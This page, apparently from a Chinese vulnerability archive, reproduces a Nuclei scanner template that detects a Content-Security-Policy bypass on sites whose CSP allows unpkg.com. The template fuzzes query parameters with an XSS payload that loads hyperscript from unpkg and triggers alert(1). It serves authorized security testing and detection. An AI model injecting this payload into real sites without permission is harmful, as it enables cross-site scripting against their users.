---
title: 'unpkg-hyperscript-csp-bypass: Content-Security-Policy Bypass - Unpkg Hyperscript'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Unpkg Hyperscript
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/unpkg-hyperscript-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/VSclIVWT-Wfj942_FUI-ReHDGN3HSvPHyTJEYsX2hqTOF5en9KRs2wPbM0hTyEi6P6oLaSYWXmCgBeRSGl9sIFeyxvEBdDQAbsbGM1HrgbhLGD-tkwGp_jfrog
references:
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://github.com/CanardMandarin/csp-bypass
- https://unpkg.com/csp-bypass
- https://github.com/CanardMandarin/csp-bypass/blob/master/README.md
- https://stackoverflow.com/questions/71513983/add-unpkg-to-content-security-policy-csp
- https://www.unpkg.com/csp-bypass@1.0.2/dist/sval-classic.js
---

# unpkg-hyperscript-csp-bypass: Content-Security-Policy Bypass - Unpkg Hyperscript

> 数据来源：[BiuPoC](https://poc.biu.life/ti/VSclIVWT-Wfj942_FUI-ReHDGN3HSvPHyTJEYsX2hqTOF5en9KRs2wPbM0hTyEi6P6oLaSYWXmCgBeRSGl9sIFeyxvEBdDQAbsbGM1HrgbhLGD-tkwGp_jfrog) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Unpkg Hyperscript
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: unpkg-hyperscript-csp-bypass

info:
  name: Content-Security-Policy Bypass - Unpkg Hyperscript
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,unpkg-hyperscript,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "unpkg.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: unpkg_hyperscript_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://unpkg.com/hyperscript.org"></script><x _="on load alert(1)">'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "unpkg_hyperscript_csp_xss == true"
# digest: 4a0a0047304502205e875371e1956deccbcac5e0c24d53773248984105df0809c5d9e547db5365e8022100877ebd63030f3e06ce200630769edc4e6afecbc1fb67388c49cf87a77ed2afc1:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_unpkg-hyperscript-csp-bypass-content-security-policy-bypass-unpkg-hyperscript.yaml`](../../pocs/2025/2025_unpkg-hyperscript-csp-bypass-content-security-policy-bypass-unpkg-hyperscript.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/unpkg-hyperscript-csp-bypass.yaml
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://github.com/CanardMandarin/csp-bypass
- https://unpkg.com/csp-bypass
- https://github.com/CanardMandarin/csp-bypass/blob/master/README.md
- https://stackoverflow.com/questions/71513983/add-unpkg-to-content-security-policy-csp
- https://www.unpkg.com/csp-bypass@1.0.2/dist/sval-classic.js
